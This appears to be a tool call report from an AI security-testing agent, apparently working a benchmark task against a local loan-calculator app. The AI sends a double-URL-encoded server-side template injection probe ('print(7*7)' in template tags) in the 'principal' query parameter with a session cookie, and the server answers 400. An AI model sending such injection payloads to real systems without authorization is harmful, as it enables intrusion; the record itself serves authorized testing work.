# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-20
- **Identifier**: test_double_url_encode_princip
- **Call ID**: 3JDZ0dbnxYDTncKqmKjQcpxT5uQ

## Parameters

Parameter generation took **47.78s**

### Raw AI Response

``````````
{"@action":"call-tool","tool":"do_http_request","identifier":"test_double_url_encode_principal","params":{"timeout":10,"redirect-times":0,"keyword":"loan_principal","https":"auto"},"nonce":"4mhFy"}
<|TOOL_PARAM_packet_4mhFy|>
GET /total_loan_payments?principal=%257b%2525print(7*7)%257d%2525&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
Accept: */*

<|TOOL_PARAM_packet_END_4mhFy|>
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: loan_principal
method: GET
packet: |
    GET /total_loan_payments?principal=%257b%2525print(7*7)%257d%2525&payment=212.47&term=60 HTTP/1.1
    Host: 127.0.0.1:32848
    User-Agent: Mozilla/5.0
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
    Accept: */*
redirect-times: 0
show-request: "no"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32848/total_loan_payments?principal=%257b%2525print(7*7)%257d%2525&payment=212.47&term=60 (https=false)
[info] request packet (233 bytes):
GET /total_loan_payments?principal=%257b%2525print(7*7)%257d%2525&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
Accept: */*


[info] remote 127.0.0.1:32848 is open
[info] dns: 78ns, connect: 225.952µs, server: 4.93323ms, total: 6.395228ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 48)
[info] response packet [size:302] saved to /home/djx/yakit-projects/temp/http-response-2985380985.txt
[info] response packet (302 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 07:17:10 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.
[info] searching keyword pattern: loan_principal
[info] keyword match:
   9 | Content-Type: text/html; charset=utf-8
  10 | Content-Length: 48
  11 | 
  12 > Computed `loan_principal` value is not a number.
                  ^~~~~~~~~~~~~~~                      

``````````

## STDERR

(empty)
